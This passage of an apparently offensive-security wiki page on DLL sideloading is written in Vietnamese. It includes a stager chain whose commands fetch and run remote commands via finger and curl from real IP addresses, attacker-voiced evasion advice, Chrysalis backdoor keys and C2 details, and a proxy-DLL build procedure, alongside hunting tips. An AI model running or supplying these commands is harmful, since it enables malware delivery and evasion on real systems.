3. **Blob payload được mã hóa** – thường được lưu dưới dạng `<name>.tmp` trong cùng thư mục. Sau khi ánh xạ payload đã giải mã vào bộ nhớ, loader xóa tệp TMP để hủy chứng cứ pháp y.

Ghi chú về tradecraft:

* Việc đổi tên EXE đã ký (trong khi giữ nguyên `OriginalFileName` ban đầu trong header PE) cho phép nó giả dạng binary Windows nhưng vẫn giữ chữ ký của nhà cung cấp, vì vậy hãy bắt chước thói quen của Ink Dragon là thả các binary trông như `conhost.exe` nhưng thực chất là tiện ích AMD/NVIDIA.
* Vì executable vẫn được tin cậy, hầu hết các biện pháp kiểm soát allowlisting chỉ cần DLL độc hại của bạn nằm bên cạnh nó. Hãy tập trung tùy chỉnh DLL loader; tiến trình cha đã ký thường có thể chạy mà không cần chỉnh sửa.
* Trình giải mã của ShadowPad yêu cầu blob TMP nằm cạnh loader và có thể ghi được để nó xóa trắng tệp sau khi ánh xạ. Hãy giữ thư mục ở trạng thái có thể ghi cho đến khi payload được tải; khi đã ở trong bộ nhớ, có thể xóa tệp TMP an toàn để bảo đảm OPSEC.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Chuỗi sideloading stager LOLBAS + archive theo giai đoạn (finger → tar/curl → WMI)

Các operator kết hợp DLL sideloading với LOLBAS để artifact tùy chỉnh duy nhất trên ổ đĩa là DLL độc hại nằm cạnh EXE đáng tin cậy:<sup>[[1]](#references)</sup>

- **Trình tải lệnh từ xa (Finger):** PowerShell ẩn khởi chạy `cmd.exe /c`, lấy lệnh từ máy chủ Finger và chuyển chúng qua pipe đến `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` lấy văn bản qua TCP/79; `| cmd` thực thi phản hồi của máy chủ, cho phép người vận hành thay đổi stage thứ hai ở phía máy chủ.

- **Tải xuống/giải nén tích hợp sẵn:** Tải xuống một tệp lưu trữ có phần mở rộng lành tính, giải nén tệp đó, rồi đặt mục tiêu sideload cùng DLL trong một thư mục `%LocalAppData%` ngẫu nhiên:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` ẩn tiến trình tải xuống và theo các chuyển hướng; `tar -xf` sử dụng tar tích hợp sẵn của Windows.

- **Khởi chạy WMI/CIM:** Khởi chạy EXE thông qua WMI để dữ liệu đo từ xa cho thấy một tiến trình do CIM tạo ra trong khi tiến trình đó tải DLL nằm cùng thư mục:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Hoạt động với các binary ưu tiên DLL cục bộ (ví dụ: `intelbq.exe`, `nearby_share.exe`); payload (ví dụ: Remcos) chạy dưới tên đáng tin cậy.

- **Săn tìm:** Cảnh báo khi `forfiles` xuất hiện đồng thời với `/p`, `/m` và `/c`; tổ hợp này ít phổ biến bên ngoài các script quản trị.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Nghiên cứu tình huống: NSIS dropper + sideload Bitdefender Submission Wizard (Chrysalis)

Một vụ xâm nhập Lotus Blossom gần đây đã lạm dụng chuỗi cập nhật đáng tin cậy để phát tán một dropper được đóng gói bằng NSIS, triển khai một DLL sideload cùng các payload hoàn toàn trong bộ nhớ.<sup>[[13]](#references)</sup>

Luồng thủ đoạn
- `update.exe` (NSIS) tạo `%AppData%\Bluetooth`, đánh dấu thư mục là **HIDDEN**, thả một tệp Bitdefender Submission Wizard đã đổi tên thành `BluetoothService.exe`, một tệp `log.dll` độc hại và một blob được mã hóa `BluetoothService`, sau đó khởi chạy EXE.
- EXE trên máy chủ nhập `log.dll` và gọi `LogInit`/`LogWrite`. `LogInit` tải blob bằng mmap; `LogWrite` giải mã blob bằng thuật toán mã hóa dòng dựa trên LCG tùy chỉnh (các hằng số **0x19660D** / **0x3C6EF35F**, vật liệu khóa được suy ra từ một hash trước đó), ghi đè bộ đệm bằng shellcode dạng rõ, giải phóng các vùng nhớ tạm và nhảy đến shellcode.
- Để tránh IAT, loader phân giải API bằng cách băm tên export sử dụng **FNV-1a basis 0x811C9DC5 + prime 0x1000193**, sau đó áp dụng phép avalanche kiểu Murmur (**0x85EBCA6B**) và so sánh với các hash mục tiêu được thêm salt.

Shellcode chính (Chrysalis)
- Giải mã một module chính giống PE bằng cách lặp lại phép cộng/XOR/trừ với khóa `gQ2JR&9;` qua năm lượt, sau đó tải động `Kernel32.dll` → `GetProcAddress` để hoàn tất việc phân giải import.
- Dựng lại các chuỗi tên DLL trong thời gian chạy bằng phép biến đổi xoay bit/XOR trên từng ký tự, sau đó tải `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Sử dụng một bộ phân giải thứ hai duyệt qua **PEB → InMemoryOrderModuleList**, phân tích từng bảng export theo khối 4 byte với phép trộn kiểu Murmur, và chỉ chuyển sang `GetProcAddress` nếu không tìm thấy hash.

Cấu hình nhúng & C2
- Cấu hình nằm bên trong tệp `BluetoothService` đã được thả xuống tại **offset 0x30808** (kích thước **0x980**) và được giải mã RC4 bằng khóa `qwhvb^435h&*7`, làm lộ URL C2 và User-Agent.
- Beacon dựng một hồ sơ máy chủ phân cách bằng dấu chấm, thêm tiền tố tag `4Q`, sau đó mã hóa RC4 bằng khóa `vAuig34%^325hGV` trước khi gọi `HttpSendRequestA` qua HTTPS. Phản hồi được giải mã RC4 và phân phối bằng một bộ chuyển đổi tag (`4T` shell, `4V` thực thi tiến trình, `4W/4X` ghi tệp, `4Y` đọc/exfil, `4\\` gỡ cài đặt, `4` liệt kê ổ đĩa/tệp + các trường hợp truyền theo từng khối).
- Chế độ thực thi được kiểm soát bằng đối số CLI: không có đối số = cài đặt cơ chế duy trì (service/khóa Run) trỏ đến `-i`; `-i` khởi chạy lại chính nó với `-k`; `-k` bỏ qua cài đặt và chạy payload.

Loader thay thế được quan sát
- Vụ xâm nhập tương tự đã thả Tiny C Compiler và thực thi `svchost.exe -nostdlib -run conf.c` từ `C:\ProgramData\USOShared\`, với `libtcc.dll` nằm cạnh đó. Mã nguồn C do kẻ tấn công cung cấp nhúng shellcode, được biên dịch và chạy trong bộ nhớ mà không ghi một PE xuống ổ đĩa. Hãy tái tạo bằng:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Giai đoạn biên dịch và chạy dựa trên TCC này đã nhập `Wininet.dll` trong thời gian chạy và tải shellcode giai đoạn thứ hai từ một URL được hardcode, tạo ra một trình tải linh hoạt giả dạng một lần chạy trình biên dịch.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Tải DLL cạnh tiến trình đã ký với proxy export + treo luồng tiến trình chủ

Một số chuỗi tải DLL cạnh tiến trình thêm **kỹ thuật tăng độ ổn định** để tiến trình chủ hợp pháp tiếp tục chạy đủ lâu, cho phép tải các giai đoạn sau một cách suôn sẻ thay vì gặp sự cố sau khi DLL độc hại được tải.<sup>[[11]](#references)</sup>

Mẫu đã quan sát
- Đặt một EXE đáng tin cậy cạnh một DLL độc hại, sử dụng tên dependency được mong đợi, chẳng hạn như `version.dll`.
- DLL độc hại **proxy mọi export được mong đợi** về DLL hệ thống thực (ví dụ: `%SystemRoot%\\System32\\version.dll`) để quá trình phân giải import vẫn thành công và tiến trình chủ tiếp tục hoạt động.
- Sau khi được tải, DLL độc hại **vá entry point của tiến trình chủ** để luồng chính rơi vào một vòng lặp `Sleep` vô hạn thay vì thoát hoặc chạy các đường dẫn mã sẽ chấm dứt tiến trình.
- Một luồng mới thực hiện công việc độc hại thực sự: giải mã tên hoặc đường dẫn DLL giai đoạn tiếp theo (RC4/XOR là các phương pháp phổ biến), sau đó khởi chạy DLL bằng `LoadLibrary`.

Tại sao điều này quan trọng
- Proxy DLL thông thường duy trì khả năng tương thích API, nhưng không đảm bảo tiến trình chủ tiếp tục chạy đủ lâu cho các giai đoạn tiếp theo.
- Treo luồng chính trong `Sleep(INFINITE)` là một cách đơn giản để giữ tiến trình đã ký thường trú trong khi trình tải thực hiện giải mã, dàn dựng hoặc khởi tạo kết nối mạng trong một luồng worker.
- Chỉ tìm kiếm một `DllMain` đáng ngờ có thể bỏ sót mẫu này nếu hành vi đáng chú ý diễn ra sau khi entry point của tiến trình chủ được vá và một luồng phụ được khởi chạy.

Quy trình tối thiểu
1. Sao chép EXE đã ký và xác định DLL mà nó phân giải từ thư mục cục bộ.
2. Tạo một DLL proxy export cùng các hàm và chuyển tiếp chúng đến DLL hợp pháp.
3. Trong `DllMain(DLL_PROCESS_ATTACH)`, tạo một luồng worker.
4. Từ luồng đó, vá entry point của tiến trình chủ hoặc routine khởi chạy luồng chính để nó lặp lại `Sleep`.
5. Giải mã tên/cấu hình của DLL giai đoạn tiếp theo rồi gọi `LoadLibrary` hoặc ánh xạ thủ công payload.

Các hướng điều tra phòng thủ
- Các tiến trình đã ký tải `version.dll` hoặc những thư viện phổ biến tương tự từ thư mục ứng dụng của chính chúng thay vì từ `System32`.
- Các bản vá bộ nhớ tại entry point của tiến trình ngay sau khi tải image, đặc biệt là các lệnh nhảy/gọi được chuyển hướng đến `Sleep`/`SleepEx`.
- Các luồng do DLL proxy tạo ra, ngay lập tức gọi `LoadLibrary` trên DLL thứ hai có tên đã được giải mã.
- Các DLL proxy đầy đủ export được đặt cạnh tệp thực thi của nhà cung cấp bên trong các thư mục dàn dựng có thể ghi, chẳng hạn như `ProgramData`, `%TEMP%` hoặc đường dẫn đến các tệp lưu trữ đã giải nén.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Red Canary – Nhận định tình báo: Tháng 1 năm 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Leo thang đặc quyền bằng TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: Chiếm quyền DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Chiếm quyền DLL trong Windows. Ví dụ C đơn giản.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore triển khai malware mới nhắm vào châu Âu](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Khi chiếm quyền DLL gặp các công cụ hỗ trợ của Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Những bản sao kỹ thuật số: Phân tích các chiến dịch mạo danh đang phát triển, phát tán Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Những lợi ích hội tụ: Phân tích các cụm mối đe dọa nhắm vào một chính phủ Đông Nam Á](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Bên trong Ink Dragon: Hé lộ mạng lưới chuyển tiếp và hoạt động bên trong của một chiến dịch tấn công bí mật](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Cửa hậu Chrysalis: Phân tích chuyên sâu bộ công cụ của Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – Chuỗi HTB Bruno ZipSlip → chiếm quyền DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Theo dõi các chiến dịch gián điệp năm 2026 của APT Iran Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – Phần tử `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – Phần tử `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – Phần tử `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – Phần tử `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – Phần tử `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – Phần tử `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Nhanh và quyết liệt: Các hoạt động của Nimbus Manticore trong cuộc xung đột Iran](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Hành động của tác vụ](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 nhắm vào chính phủ và cơ sở hạ tầng trọng yếu Đông Nam Á](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Tái dựng và phát hiện hành vi chiếm quyền DLL theo thứ tự tìm kiếm của Windows bằng Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Xây dựng thư viện native bằng Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native export bằng Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Thứ tự tìm kiếm thư viện liên kết động](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Định dạng PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Phát hiện một biến thể SectopRAT được nhúng trong phần mềm hợp pháp](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Đánh cắp LIGHTSHOW (Phần Một)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Chiến dịch FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Framework tải .NET dựa trên XAML NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks chiếm dụng cơ chế quảng bá thương hiệu của Sogou Input Method để phát tán malware](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
